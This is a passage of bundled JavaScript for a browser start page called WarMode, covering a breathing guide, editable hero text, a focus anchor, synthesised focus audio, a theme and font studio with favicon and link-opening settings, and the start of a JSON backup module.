  if (rafId !== null) {
    stopBreathing(true);
    return;
  }

  const overlay = document.getElementById('breathe-overlay');
  const anchor = document.getElementById('breathe-anchor');
  if (!overlay && !anchor) return;

  bindChimeToggle();
  sessionStartMs = performance.now();
  lastPhaseIdx = -1;
  document.body.classList.add('breathing');
  setHintPressed(true);
  if (anchor) anchor.classList.add('active');

  if (overlay) {
    prepareModal('breathe-overlay');
    overlay.classList.add('show');
    focusFirst('breathe-overlay');
  }

  updateVisualFrame(sessionStartMs);
  showToast('Box Breathing Started (4-4-4-4 · 64s)');
}

function stopBreathingGuide() {
  if (rafId !== null) stopBreathing(false);
}
    exports["toggleBreathing"] = toggleBreathing;
    exports["stopBreathingGuide"] = stopBreathingGuide;
  });

  __def("hero", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;

/**
 * Hero Module - Editable hero text + terminal prompt
 */



const FIELDS = [
  { id: 'greeting', key: 'HERO_GREET', fallback: 'Welcome', singleLine: true },
  { id: 'subline-text', key: 'HERO_SUB', fallback: 'Focused. Productive. Private.', singleLine: false },
  { id: 'prompt-user', key: 'PROMPT_USER', fallback: 'user@warmode', singleLine: true },
  { id: 'prompt-path', key: 'PROMPT_PATH', fallback: '~', singleLine: true },
  { id: 'prompt-hash', key: 'PROMPT_HASH', fallback: '$', singleLine: true },
];

function setText(id, value) {
  const el = document.getElementById(id);
  if (el) el.innerText = value;
}

function getText(id, fallback, singleLine = false) {
  const el = document.getElementById(id);
  let value = el ? el.innerText.trim() : '';
  if (singleLine) value = value.replace(/[\r\n]+/g, ' ').trim();
  return value || fallback;
}

function initHero() {
  loadHeroText();
  FIELDS.forEach(({ key, singleLine }) => {
    store.subscribe(key, loadHeroText);
    if (singleLine) {
      const field = FIELDS.find(f => f.key === key);
      const el = field && document.getElementById(field.id);
      if (el) {
        el.addEventListener('keydown', (e) => {
          if (e.key === 'Enter') {
            e.preventDefault();
            el.blur();
          }
        });
      }
    }
  });
}

function loadHeroText() {
  FIELDS.forEach(({ id, key, fallback }) => {
    const val = store.get(key);
    setText(id, typeof val === 'string' && val ? val : fallback);
  });
}

function saveHeroText() {
  FIELDS.forEach(({ id, key, fallback, singleLine }) => {
    const next = getText(id, fallback, singleLine);
    store.set(key, next);
    setText(id, next);
  });
}
    exports["initHero"] = initHero;
    exports["saveHeroText"] = saveHeroText;
  });

  __def("focus", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var core = __req("core");
    var showToast = core.showToast;

/**
 * Focus Module - Mission focus anchor
 */




function setFocus(text) {
  const value = String(text ?? '').trim();
  if (!value) {
    showToast('Enter a mission to focus on');
    return;
  }
  store.set('FOCUS', value);
  renderFocus();
  showToast('🎯 Mission Locked');
}

function clearFocus() {
  store.set('FOCUS', '');
  renderFocus();
  const q = document.getElementById('q');
  if (q) q.focus();
  showToast('Mission Cleared');
}

function renderFocus() {
  const f = store.get('FOCUS');
  const el = document.getElementById('focus-anchor');
  if (!el) return;
  if (f) {
    el.innerText = `🎯 CURRENT MISSION: ${f}`;
    el.classList.add('active');
  } else {
    el.innerText = '';
    el.classList.remove('active');
  }
}
    exports["setFocus"] = setFocus;
    exports["clearFocus"] = clearFocus;
    exports["renderFocus"] = renderFocus;
  });

  __def("audio", function (module, exports, __req) {
    "use strict";
    var core = __req("core");
    var showToast = core.showToast;
    var storage = __req("storage");
    var readWithLegacy = storage.readWithLegacy;

/**
 * Audio Module - Focus soundscapes synthesised with the Web Audio API.
 *
 * Playback-state separation:
 *   - `audioModeIndex` is the user's saved PREFERENCE (persisted).
 *   - `isAudioPlaying` reflects whether audio is actually outputting sound.
 *
 * Browsers block AudioContext playback until a user gesture, so the saved
 * mode is restored to the badge only; audio starts on the first explicit user
 * action. Clicking the badge when a saved mode is not yet playing starts that
 * saved mode first instead of skipping to the next mode.
 */




const STORAGE_KEY = 'warmode_audio_mode';
const AUDIO_MODES = ['Off', 'Brown Noise', 'Pink Rain', '40Hz Gamma'];

let audioCtx = null;
let activeAudioNodes = [];
let audioModeIndex = 0;
let isAudioPlaying = false;

function getAudioContext() {
  const Ctor = window.AudioContext || window.webkitAudioContext;
  if (!Ctor) return null;
  if (!audioCtx) {
    try {
      audioCtx = new Ctor();
    } catch (e) {
      return null;
    }
  }
  if (audioCtx.state === 'suspended') {
    try {
      const p = audioCtx.resume();
      if (p && typeof p.catch === 'function') p.catch(() => {});
    } catch (e) { /* autoplay policy */ }
  }
  return audioCtx;
}

function initAudio() {
  const saved = parseInt(readWithLegacy(STORAGE_KEY), 10);
  audioModeIndex = Number.isFinite(saved) && saved >= 0 && saved < AUDIO_MODES.length ? saved : 0;
  // Audio is NOT started here: browsers block playback until a user gesture.
  isAudioPlaying = false;
  updateAudioBadge();
}

function stopFocusAudio() {
  activeAudioNodes.forEach(n => {
    try { if (typeof n.stop === 'function') n.stop(); } catch (e) {}
    try { if (typeof n.disconnect === 'function') n.disconnect(); } catch (e) {}
  });
  activeAudioNodes = [];
  isAudioPlaying = false;
}

function buildNoiseBuffer(ctx, modeIdx) {
  const bufferSize = 2 * ctx.sampleRate;
  const noiseBuffer = ctx.createBuffer(1, bufferSize, ctx.sampleRate);
  const output = noiseBuffer.getChannelData(0);

  if (modeIdx === 1) {
    // Brown noise: integrated white noise, normalised.
    let lastOut = 0.0;
    for (let i = 0; i < bufferSize; i++) {
      const white = Math.random() * 2 - 1;
      output[i] = (lastOut + (0.02 * white)) / 1.02;
      lastOut = output[i];
      output[i] *= 3.2;
    }
  } else {
    // Pink noise (Paul Kellet's refined method).
    let b0 = 0, b1 = 0, b2 = 0, b3 = 0, b4 = 0, b5 = 0, b6 = 0;
    for (let i = 0; i < bufferSize; i++) {
      const white = Math.random() * 2 - 1;
      b0 = 0.99886 * b0 + white * 0.0555179;
      b1 = 0.99332 * b1 + white * 0.0750759;
      b2 = 0.96900 * b2 + white * 0.1538520;
      b3 = 0.86650 * b3 + white * 0.3104856;
      b4 = 0.55000 * b4 + white * 0.5329522;
      b5 = -0.7616 * b5 - white * 0.0168980;
      output[i] = (b0 + b1 + b2 + b3 + b4 + b5 + b6 + white * 0.5362) * 0.04;
      b6 = white * 0.115926;
    }
  }
  return noiseBuffer;
}

function startFocusAudio(modeIdx) {
  stopFocusAudio();
  if (modeIdx === 0) return false;

  const ctx = getAudioContext();
  if (!ctx) {
    showToast('Web Audio unavailable in this browser');
    return false;
  }

  try {
    const masterGain = ctx.createGain();
    masterGain.gain.value = 0.14;
    masterGain.connect(ctx.destination);
    activeAudioNodes.push(masterGain);

    if (modeIdx === 1 || modeIdx === 2) {
      const src = ctx.createBufferSource();
      src.buffer = buildNoiseBuffer(ctx, modeIdx);
      src.loop = true;

      const filter = ctx.createBiquadFilter();
      filter.type = 'lowpass';
      filter.frequency.value = modeIdx === 1 ? 420 : 1200;

      src.connect(filter);
      filter.connect(masterGain);
      src.start(0);
      activeAudioNodes.push(src, filter);
    } else if (modeIdx === 3) {
      // 40Hz gamma binaural: 200Hz left, 240Hz right → 40Hz beat.
      const merger = ctx.createChannelMerger(2);
      const oscL = ctx.createOscillator();
      const oscR = ctx.createOscillator();
      oscL.type = 'sine';
      oscR.type = 'sine';
      oscL.frequency.value = 200;
      oscR.frequency.value = 240;

      const gainL = ctx.createGain();
      const gainR = ctx.createGain();
      gainL.gain.value = 0.5;
      gainR.gain.value = 0.5;

      oscL.connect(gainL);
      gainL.connect(merger, 0, 0);
      oscR.connect(gainR);
      gainR.connect(merger, 0, 1);
      merger.connect(masterGain);
      oscL.start();
      oscR.start();
      activeAudioNodes.push(oscL, oscR, gainL, gainR, merger);
    }
  } catch (e) {
    stopFocusAudio();
    showToast('Could not start focus audio');
    return false;
  }

  isAudioPlaying = true;
  return true;
}

function cycleAudio() {
  // If a non-Off mode was restored from storage after reload but is not yet
  // playing, start THAT saved mode first instead of skipping it.
  if (!isAudioPlaying && audioModeIndex > 0) {
    const started = startFocusAudio(audioModeIndex);
    if (!started) {
      // If Web Audio is unavailable, still allow cycling the saved preference.
      audioModeIndex = (audioModeIndex + 1) % AUDIO_MODES.length;
      try { localStorage.setItem(STORAGE_KEY, String(audioModeIndex)); } catch (e) {}
      updateAudioBadge();
      return;
    }
    updateAudioBadge();
    showToast(`Focus Audio: ${AUDIO_MODES[audioModeIndex]}`);
    return;
  }

  audioModeIndex = (audioModeIndex + 1) % AUDIO_MODES.length;
  try { localStorage.setItem(STORAGE_KEY, String(audioModeIndex)); } catch (e) {}
  startFocusAudio(audioModeIndex);
  updateAudioBadge();
  showToast(`Focus Audio: ${AUDIO_MODES[audioModeIndex]}`);
}

function toggleAudio() {
  if (isAudioPlaying) {
    stopFocusAudio();
    updateAudioBadge();
    showToast('Focus Audio: Off');
  } else {
    cycleAudio();
  }
}

function updateAudioBadge() {
  const badge = document.getElementById('audio-status');
  if (!badge) return;
  const isMac = typeof navigator !== 'undefined' && /Mac|iPhone|iPad|iPod/i.test(navigator.platform || navigator.userAgent || '');
  const shortcut = isMac ? '⌥A' : 'Alt+A';
  const suffix = audioModeIndex > 0 && !isAudioPlaying ? ' (paused)' : '';
  badge.innerHTML = `🎧 ${AUDIO_MODES[audioModeIndex]}${suffix} <kbd data-k="A">${shortcut}</kbd>`;
  // "playing" reflects actual audio output, not the saved preference.
  badge.classList.toggle('playing', isAudioPlaying);
  badge.setAttribute('aria-pressed', String(isAudioPlaying));
  badge.setAttribute(
    'aria-label',
    `Focus audio: ${AUDIO_MODES[audioModeIndex]}${isAudioPlaying ? ', playing' : ', not playing'}`
  );
}

function stopAudio() {
  stopFocusAudio();
  updateAudioBadge();
}

function getAudioModeIndex() {
  return audioModeIndex;
}

function getIsAudioPlaying() {
  return isAudioPlaying;
}


    exports["initAudio"] = initAudio;
    exports["startFocusAudio"] = startFocusAudio;
    exports["cycleAudio"] = cycleAudio;
    exports["toggleAudio"] = toggleAudio;
    exports["stopAudio"] = stopAudio;
    exports["getAudioModeIndex"] = getAudioModeIndex;
    exports["getIsAudioPlaying"] = getIsAudioPlaying;
    exports["AUDIO_MODES"] = AUDIO_MODES;
  });

  __def("theme", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var core = __req("core");
    var showToast = core.showToast;
    var FALLBACK_ICON = core.FALLBACK_ICON;
    var letterIcon = core.letterIcon;
    var escapeHTML = core.escapeHTML;
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;
    var focusFirst = modal.focusFirst;

/**
 * Theme Module - Curated dark palette system + light/dark mode toggle
 *
 * Architecture:
 *   - `DARK_THEMES` is an ordered list of premium dark palettes. The numeric
 *     index persisted in `warmode_theme` is the position in this list.
 *   - `LIGHT_THEME` is applied when Dark Mode is switched off. It is NOT part
 *     of the cycle: cycling always lands back on a dark palette.
 *   - `warmode_theme_id` stores the resolved theme id so the inline pre-paint
 *     bootstrap in index.html can apply the palette before first paint
 *     (prevents a flash of the default theme).
 *   - All color values live in css/themes.css; this module only owns ids,
 *     names, ordering, and mode state.
 */





/** Premium dark palettes, in cycle order. */
const DARK_THEMES = [
  { name: 'Agni', id: 'agni' },
  { name: 'Sagar', id: 'sagar' },
  { name: 'Van', id: 'van' },
  { name: 'Akasha', id: 'akasha' },
  { name: 'Himadri', id: 'himadri' },
  { name: 'Aranya', id: 'aranya' },
  { name: 'Calm Dark', id: 'calm' },
  { name: 'HackTheBox', id: 'htb' },
  { name: 'Catppuccin', id: 'catppuccin' },
  { name: 'GitHub', id: 'github' },
  { name: 'VS Code', id: 'vscode' },
  { name: 'Nord', id: 'nord' },
  { name: 'Claude', id: 'claude' },
  { name: 'ChatGPT', id: 'chatgpt' },
  { name: 'Atom', id: 'atom' },
  { name: 'Athena OS', id: 'athena' },
  { name: 'Kali Linux', id: 'kali' },
];

/** Eye-care light palettes (low-glare, zero pure white). */
const LIGHT_THEMES = [
  { name: 'Daylight', id: 'daylight' },
  { name: 'Warm Linen', id: 'linen' },
  { name: 'Soft Sage', id: 'sage' },
  { name: 'Arctic Mist', id: 'frost' },
];

/** Applied by default when Dark Mode is off. Deliberately excluded from the dark cycle. */
const LIGHT_THEME = LIGHT_THEMES[0];

const THEME_META = {
  agni:       { desc: 'Warm charcoal & ember',       swatches: ['#14100E', '#1D1714', '#D88444', '#7FB98A'] },
  sagar:      { desc: 'Deep navy & ocean cyan',      swatches: ['#0C141C', '#121E28', '#6BA7C4', '#72BF9D'] },
  van:        { desc: 'Forest moss & sage',          swatches: ['#0D140E', '#131D15', '#7CA97E', '#D1B26E'] },
  akasha:     { desc: 'Indigo dusk & soft lilac',    swatches: ['#120F1B', '#191528', '#A093D8', '#82C0A2'] },
  himadri:    { desc: 'Nordic slate & pale ice',     swatches: ['#1B2027', '#222831', '#93ACC1', '#8FBF9F'] },
  aranya:     { desc: 'Misty pine & jade',           swatches: ['#0D1615', '#131F1D', '#72AB9E', '#82C39D'] },
  calm:       { desc: 'Neutral warm charcoal',       swatches: ['#13171D', '#1A2028', '#82A8C6', '#86B893'] },
  htb:        { desc: 'OffSec obsidian & lime',      swatches: ['#0E131A', '#151C25', '#86AC54', '#D6B462'] },
  catppuccin: { desc: 'Mocha navy & pastel mauve',   swatches: ['#1E1E2E', '#262637', '#BC9DE4', '#A2DBA0'] },
  github:     { desc: 'GitHub dark slate & blue',    swatches: ['#0E1218', '#161B22', '#63A3EB', '#58B868'] },
  vscode:     { desc: 'Dark+ graphite & sky blue',   swatches: ['#1A1A1D', '#222226', '#5DA7E8', '#8FBF7F'] },
  nord:       { desc: 'Arctic frost & aurora cyan',  swatches: ['#2E3440', '#383F4E', '#9ECBD8', '#A1BD8B'] },
  claude:     { desc: 'Paper-ink black & terracotta',swatches: ['#1F1E1D', '#272523', '#D48E70', '#8FAF96'] },
  chatgpt:    { desc: 'Graphite & emerald mint',     swatches: ['#1E1F20', '#262728', '#57B59A', '#D1A460'] },
  atom:       { desc: 'One Dark slate & sky',        swatches: ['#1B1D21', '#23262C', '#7AA9DA', '#96C179'] },
  athena:     { desc: 'Security purple & violet',    swatches: ['#110F17', '#181522', '#A38FD1', '#7EC39B'] },
  kali:       { desc: 'Terminal black & Kali blue',  swatches: ['#0D1218', '#131B24', '#669CEB', '#74C891'] },
  daylight:   { desc: 'Warm parchment, zero glare',  swatches: ['#E8E1D3', '#F1ECE2', '#2B5D9B', '#266D45'] },
  linen:      { desc: 'Sepia e-ink warm paper',      swatches: ['#EAE0CC', '#F3EADA', '#9E4D1F', '#2F6E49'] },
  sage:       { desc: 'Calm botanical mist paper',   swatches: ['#DCE3DC', '#E7ECE7', '#2B6B56', '#865B0B'] },
  frost:      { desc: 'Soft cool-slate daylight',    swatches: ['#DCE2EA', '#E7ECF2', '#2C5FA8', '#236E4A'] },
};

const THEME_INDEX_KEY = 'warmode_theme';
const THEME_ID_KEY = 'warmode_theme_id';
const LIGHT_THEME_ID_KEY = 'warmode_light_theme_id';
const DARK_MODE_KEY = 'warmode_dark';
const FONT_KEY = 'warmode_font';

const FONT_PRESETS = [
  { id: 'modern', label: 'Modern Crisp',   sample: 'Barlow Condensed', desc: 'Barlow Condensed + Inter + JetBrains Mono', css: "'Barlow Condensed', sans-serif" },
  { id: 'cyber',  label: 'Cyber Tactical', sample: 'Rajdhani',         desc: 'Rajdhani + Inter + JetBrains Mono',         css: "'Rajdhani', sans-serif" },
  { id: 'mono',   label: 'Pure Terminal',  sample: 'JetBrains Mono',   desc: '100% monospace everywhere',                 css: "'JetBrains Mono', monospace" },
  { id: 'system', label: 'System Offline', sample: 'Native UI',        desc: 'Zero external font requests',               css: "system-ui, -apple-system, sans-serif" },
];

function getFontPreset() {
  const id = localStorage.getItem(FONT_KEY);
  return FONT_PRESETS.find(f => f.id === id) || FONT_PRESETS[0];
}

function applyFontPreset(id) {
  const preset = FONT_PRESETS.find(f => f.id === id) || FONT_PRESETS[0];
  localStorage.setItem(FONT_KEY, preset.id);
  document.documentElement.dataset.font = preset.id;
  renderThemeStudio();
  return preset;
}

/** Favicon privacy modes. Defaults to 'off' (no external requests). */
const FAVICON_MODE_OFF = 'off';
const FAVICON_MODE_LETTER = 'letter';
const FAVICON_MODE_GOOGLE = 'google';
const FAVICON_MODE_KEY = 'warmode_favicon_mode';
const FAVICON_MODES = [FAVICON_MODE_OFF, FAVICON_MODE_LETTER, FAVICON_MODE_GOOGLE];

/** Google favicon service URL. Reveals the requested domain to that service. */
function googleFaviconUrl(domain) {
  return `https://www.google.com/s2/favicons?domain=${encodeURIComponent(domain)}&sz=64`;
}

/**
 * Resolve the favicon URL for a domain according to the current privacy mode.
 * 'off' and 'letter' never make an external request; 'google' does.
 */
function getFaviconUrl(domain) {
  const mode = getFaviconMode();
  if (mode === FAVICON_MODE_OFF) return FALLBACK_ICON;
  if (mode === FAVICON_MODE_LETTER) return letterIcon(domain);
  return googleFaviconUrl(domain);
}

function getFaviconMode() {
  const raw = localStorage.getItem(FAVICON_MODE_KEY);
  return FAVICON_MODES.includes(raw) ? raw : FAVICON_MODE_OFF;
}

function setFaviconMode(mode) {
  if (!FAVICON_MODES.includes(mode)) return false;
  localStorage.setItem(FAVICON_MODE_KEY, mode);
  return true;
}

function cycleFaviconMode() {
  const current = getFaviconMode();
  const idx = FAVICON_MODES.indexOf(current);
  const next = FAVICON_MODES[(idx + 1) % FAVICON_MODES.length];
  setFaviconMode(next);
  updateFaviconStatusUI();
  return next;
}

const FAVICON_LABELS = {
  [FAVICON_MODE_OFF]: 'Off',
  [FAVICON_MODE_LETTER]: 'Letter',
  [FAVICON_MODE_GOOGLE]: 'Google',
};

/** Refresh the favicon status badge text to reflect the current mode. */
function updateFaviconStatusUI() {
  const el = document.getElementById('favicon-status');
  if (!el) return;
  const mode = getFaviconMode();
  el.textContent = `🌐 Favicon ${FAVICON_LABELS[mode]}`;
  el.setAttribute(
    'aria-label',
    `Favicon privacy mode: ${FAVICON_LABELS[mode]} (Off / Local Letter / Google Favicon)`,
  );
}

/** Initialise the favicon status badge on first load. */
function initFaviconUI() {
  updateFaviconStatusUI();
}

/* =========================================================
   Link opening behaviour
   ========================================================= */
const LINK_MODE_CURRENT = 'current';
const LINK_MODE_NEWTAB = 'newtab';
const LINK_MODE_KEY = 'warmode_link_mode';
const LINK_MODES = [LINK_MODE_CURRENT, LINK_MODE_NEWTAB];

function getLinkOpenMode() {
  const raw = localStorage.getItem(LINK_MODE_KEY);
  return LINK_MODES.includes(raw) ? raw : LINK_MODE_CURRENT;
}

function setLinkOpenMode(mode) {
  if (!LINK_MODES.includes(mode)) return false;
  localStorage.setItem(LINK_MODE_KEY, mode);
  return true;
}

function cycleLinkOpenMode() {
  const current = getLinkOpenMode();
  const idx = LINK_MODES.indexOf(current);
  const next = LINK_MODES[(idx + 1) % LINK_MODES.length];
  setLinkOpenMode(next);
  updateLinkStatusUI();
  return next;
}

const LINK_LABELS = {
  [LINK_MODE_CURRENT]: 'Current tab',
  [LINK_MODE_NEWTAB]: 'New tab',
};

/** Refresh the link-open-mode badge text. */
function updateLinkStatusUI() {
  const el = document.getElementById('link-status');
  if (!el) return;
  const mode = getLinkOpenMode();
  el.textContent = `🔗 Links ${LINK_LABELS[mode]}`;
  el.setAttribute(
    'aria-label',
    `Open links in: ${LINK_LABELS[mode]} (Current tab / New tab)`,
  );
}

/** Initialise the link-open-mode badge on first load. */
function initLinkUI() {
  updateLinkStatusUI();
}

/**
 * Open a URL respecting the saved link-opening preference and any modifier
 * keys on the triggering event. Ctrl/Cmd+click always opens in a new tab.
 * New-tab openings are isolated (opener = null) to avoid tabnabbing.
 */
function openLink(url, event) {
  if (!url || url === '#') return;
  const newTab =
    getLinkOpenMode() === LINK_MODE_NEWTAB ||
    (event && (event.ctrlKey || event.metaKey));
  try {
    if (newTab) {
      const win = window.open(url, '_blank');
      if (win) win.opener = null;
    } else {
      window.location.href = url;
    }
  } catch (e) {
    window.location.href = url;
  }
}

/** All selectable themes, exposed for UIs that list them. */
const THEMES = [...DARK_THEMES, ...LIGHT_THEMES];

function getLightTheme() {
  const id = localStorage.getItem(LIGHT_THEME_ID_KEY);
  return LIGHT_THEMES.find(t => t.id === id) || LIGHT_THEME;
}

function getThemeIndex() {
  const raw = parseInt(localStorage.getItem(THEME_INDEX_KEY), 10);
  if (!Number.isFinite(raw)) return 0;
  return ((raw % DARK_THEMES.length) + DARK_THEMES.length) % DARK_THEMES.length;
}

/** Dark Mode is on unless the user explicitly stored '0'. */
function isDarkMode() {
  return localStorage.getItem(DARK_MODE_KEY) !== '0';
}

function persist(themeId, index, dark) {
  localStorage.setItem(THEME_ID_KEY, themeId);
  localStorage.setItem(THEME_INDEX_KEY, String(index));
  localStorage.setItem(DARK_MODE_KEY, dark ? '1' : '0');
}

function paint(themeId, displayName) {
  const dark = isDarkMode();
  document.documentElement.dataset.theme = themeId;
  document.documentElement.classList.toggle('light-mode', !dark);

  const k = document.getElementById('theme-name');
  if (k) k.textContent = displayName;

  const toggle = document.getElementById('dark-mode-toggle');
  if (toggle) {
    toggle.setAttribute('aria-checked', String(dark));
    toggle.classList.toggle('is-dark', dark);
    toggle.setAttribute('aria-label', dark ? 'Dark Mode on — switch to Eye-Care Light Mode' : 'Light Mode on — switch to Dark Mode');
    const label = document.getElementById('dark-mode-label');
    if (label) label.textContent = dark ? 'Dark' : 'Light';
  }
  renderThemeStudio();
}

/**
 * Apply a dark palette by index. Switching to any dark palette also turns
 * Dark Mode back on, which is what a user expects after picking a theme.
 */
function applyTheme(index) {
  const safeIdx = ((index % DARK_THEMES.length) + DARK_THEMES.length) % DARK_THEMES.length;
  const theme = DARK_THEMES[safeIdx];
  persist(theme.id, safeIdx, true);
  paint(theme.id, theme.name);
  store.set('THEME', safeIdx);
  return theme;
}

/** Apply an eye-care light palette by id (defaults to 'daylight'). */
function applyLightTheme(id) {
  const theme = LIGHT_THEMES.find(t => t.id === id) || LIGHT_THEME;
  localStorage.setItem(LIGHT_THEME_ID_KEY, theme.id);
  persist(theme.id, getThemeIndex(), false);
  paint(theme.id, theme.name);
  return theme;
}

/** Switch between the selected dark palette and the selected eye-care light palette. */
function setDarkMode(enabled, announce = false) {
  const dark = Boolean(enabled);
  if (dark) {
    applyTheme(getThemeIndex());
  } else {
    const lt = getLightTheme();
    persist(lt.id, getThemeIndex(), false);
    paint(lt.id, lt.name);
  }
  if (announce) {
    const active = getActiveTheme();
    showToast(dark ? `🌙 Dark Mode · ${active.name}` : `☀️ Eye-Care Light · ${active.name}`);
  }
  return dark;
}

function toggleDarkMode() {
  return setDarkMode(!isDarkMode(), true);
}

/** Advance to the next dark palette (always exits light mode). */
function cycleTheme() {
  const next = (getThemeIndex() + 1) % DARK_THEMES.length;
  const theme = applyTheme(next);
  showToast(`Theme: ${theme.name}`);
  return theme;
}

function applyThemeByQuery(query) {
  const q = String(query || '').trim().toLowerCase();
  if (!q) return null;
  const darkIdx = DARK_THEMES.findIndex(t => t.id === q || t.name.toLowerCase() === q)
    ?? -1;
  const matchedDarkIdx = darkIdx >= 0
    ? darkIdx
    : DARK_THEMES.findIndex(t => t.id.includes(q) || t.name.toLowerCase().includes(q));
  if (matchedDarkIdx >= 0) {
    const theme = applyTheme(matchedDarkIdx);
    showToast(`Theme: ${theme.name}`);
    return theme;
  }
  const matchedLight = LIGHT_THEMES.find(t => t.id === q || t.name.toLowerCase() === q)
    || LIGHT_THEMES.find(t => t.id.includes(q) || t.name.toLowerCase().includes(q));
  if (matchedLight) {
    const theme = applyLightTheme(matchedLight.id);
    showToast(`Eye-Care Light: ${theme.name}`);
    return theme;
  }
  return null;
}

function initTheme() {
  applyFontPreset(getFontPreset().id);
  if (!isDarkMode()) {
    setDarkMode(false);
    return getLightTheme();
  }
  return applyTheme(getThemeIndex());
}

/** Currently displayed palette, regardless of mode. */
function getActiveTheme() {
  if (!isDarkMode()) return getLightTheme();
  return DARK_THEMES[getThemeIndex()] || DARK_THEMES[0];
}

function renderThemeStudio() {
  const darkGrid = document.getElementById('theme-dark-grid');
  const lightGrid = document.getElementById('theme-light-grid');
  if (!darkGrid || !lightGrid) return;

  const active = getActiveTheme();

  const buildCards = (list, isLight) => list.map((t) => {
    const meta = THEME_META[t.id] || { desc: '', swatches: ['#14100E', '#1C1714', '#E08238', '#7FB98A'] };
    const isActive = active.id === t.id;
    const dots = meta.swatches
      .map(hex => `<span class="theme-swatch" style="background:${escapeHTML(hex)}"></span>`)
      .join('');
    return `
      <button type="button" class="theme-card${isActive ? ' active' : ''}" data-theme-id="${escapeHTML(t.id)}" data-light="${isLight ? '1' : '0'}">
        <div class="theme-card__top">
          <span class="theme-card__name">${escapeHTML(t.name)}</span>
          ${isActive ? '<span class="theme-card__badge">✓ Active</span>' : ''}
        </div>
        <div class="theme-swatches">${dots}</div>
        <div class="theme-card__desc">${escapeHTML(meta.desc)}</div>
      </button>
    `;
  }).join('');

  darkGrid.innerHTML = buildCards(DARK_THEMES, false);
  lightGrid.innerHTML = buildCards(LIGHT_THEMES, true);

  const onSelect = (e) => {
    const card = e.target.closest('.theme-card');
    if (!card) return;
    const id = card.dataset.themeId;
    if (card.dataset.light === '1') {
      const t = applyLightTheme(id);
      showToast(`☀️ Eye-Care Light · ${t.name}`);
    } else {
      const idx = DARK_THEMES.findIndex(x => x.id === id);
      if (idx >= 0) {
        const t = applyTheme(idx);
        showToast(`🌙 Theme: ${t.name}`);
      }
    }
  };

  darkGrid.onclick = onSelect;
  lightGrid.onclick = onSelect;

  const fontGrid = document.getElementById('theme-font-grid');
  if (fontGrid) {
    const activeFont = getFontPreset();
    fontGrid.innerHTML = FONT_PRESETS.map(f => {
      const isActive = activeFont.id === f.id;
      return `
        <button type="button" class="theme-card${isActive ? ' active' : ''}" data-font-id="${escapeHTML(f.id)}">
          <div class="theme-card__top">
            <span class="theme-card__name">${escapeHTML(f.label)}</span>
            ${isActive ? '<span class="theme-card__badge">✓ Active</span>' : ''}
          </div>
          <div class="font-card__sample" style="font-family:${escapeHTML(f.css)}">${escapeHTML(f.sample)}</div>
          <div class="theme-card__desc">${escapeHTML(f.desc)}</div>
        </button>
      `;
    }).join('');
    fontGrid.onclick = (e) => {
      const card = e.target.closest('.theme-card');
      if (!card || !card.dataset.fontId) return;
      const p = applyFontPreset(card.dataset.fontId);
      showToast(`Font: ${p.label}`);
    };
  }
}

function toggleThemeModal() {
  const modal = document.getElementById('theme-modal');
  if (!modal) return;
  const showing = !modal.classList.contains('show');
  if (showing) {
    const sc = document.getElementById('shortcuts-modal');
    if (sc && sc.classList.contains('show')) {
      sc.classList.remove('show');
      restoreModal('shortcuts-modal');
    }
    renderThemeStudio();
    prepareModal('theme-modal');
    modal.classList.add('show');
    focusFirst('theme-modal');
  } else {
    closeThemeModal();
  }
}

function closeThemeModal() {
  const modal = document.getElementById('theme-modal');
  if (modal) {
    modal.classList.remove('show');
    restoreModal('theme-modal');
  }
}
    exports["DARK_THEMES"] = DARK_THEMES;
    exports["LIGHT_THEMES"] = LIGHT_THEMES;
    exports["LIGHT_THEME"] = LIGHT_THEME;
    exports["FONT_PRESETS"] = FONT_PRESETS;
    exports["getFontPreset"] = getFontPreset;
    exports["applyFontPreset"] = applyFontPreset;
    exports["FAVICON_MODE_OFF"] = FAVICON_MODE_OFF;
    exports["FAVICON_MODE_LETTER"] = FAVICON_MODE_LETTER;
    exports["FAVICON_MODE_GOOGLE"] = FAVICON_MODE_GOOGLE;
    exports["getFaviconUrl"] = getFaviconUrl;
    exports["getFaviconMode"] = getFaviconMode;
    exports["setFaviconMode"] = setFaviconMode;
    exports["cycleFaviconMode"] = cycleFaviconMode;
    exports["updateFaviconStatusUI"] = updateFaviconStatusUI;
    exports["initFaviconUI"] = initFaviconUI;
    exports["LINK_MODE_CURRENT"] = LINK_MODE_CURRENT;
    exports["LINK_MODE_NEWTAB"] = LINK_MODE_NEWTAB;
    exports["getLinkOpenMode"] = getLinkOpenMode;
    exports["setLinkOpenMode"] = setLinkOpenMode;
    exports["cycleLinkOpenMode"] = cycleLinkOpenMode;
    exports["updateLinkStatusUI"] = updateLinkStatusUI;
    exports["initLinkUI"] = initLinkUI;
    exports["openLink"] = openLink;
    exports["THEMES"] = THEMES;
    exports["getLightTheme"] = getLightTheme;
    exports["getThemeIndex"] = getThemeIndex;
    exports["isDarkMode"] = isDarkMode;
    exports["applyTheme"] = applyTheme;
    exports["applyLightTheme"] = applyLightTheme;
    exports["setDarkMode"] = setDarkMode;
    exports["toggleDarkMode"] = toggleDarkMode;
    exports["cycleTheme"] = cycleTheme;
    exports["applyThemeByQuery"] = applyThemeByQuery;
    exports["initTheme"] = initTheme;
    exports["getActiveTheme"] = getActiveTheme;
    exports["renderThemeStudio"] = renderThemeStudio;
    exports["toggleThemeModal"] = toggleThemeModal;
    exports["closeThemeModal"] = closeThemeModal;
  });

  __def("backup", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var STORAGE_KEYS = storage.STORAGE_KEYS;
    var core = __req("core");
    var showToast = core.showToast;
    var dayKey = core.dayKey;
    var normalizeUrl = core.normalizeUrl;

/**
 * Backup Module - Export / Import all WarMode data as JSON
 *
 * Export shape:
 *   {
 *     app: "Warmode",
 *     version: 1,
 *     exportedAt: ISO_TIMESTAMP,
 *     data: { [storageKey]: serializedValue, ... }
 *   }
 *
 * Import validates the envelope (and supports legacy flat backups for backward
 * compatibility) and validates each section independently before touching
 * localStorage. Invalid sections are skipped without overwriting existing data,
 * malformed/corrupt data is rejected, URLs are sanitized at the import boundary,
 * and imported content is never executed.
 */




const BACKUP_VERSION = 1;
const EXTRA_KEYS = ['warmode_zen', 'warmode_dark', 'warmode_theme_id', 'warmode_light_theme_id', 'warmode_font'];

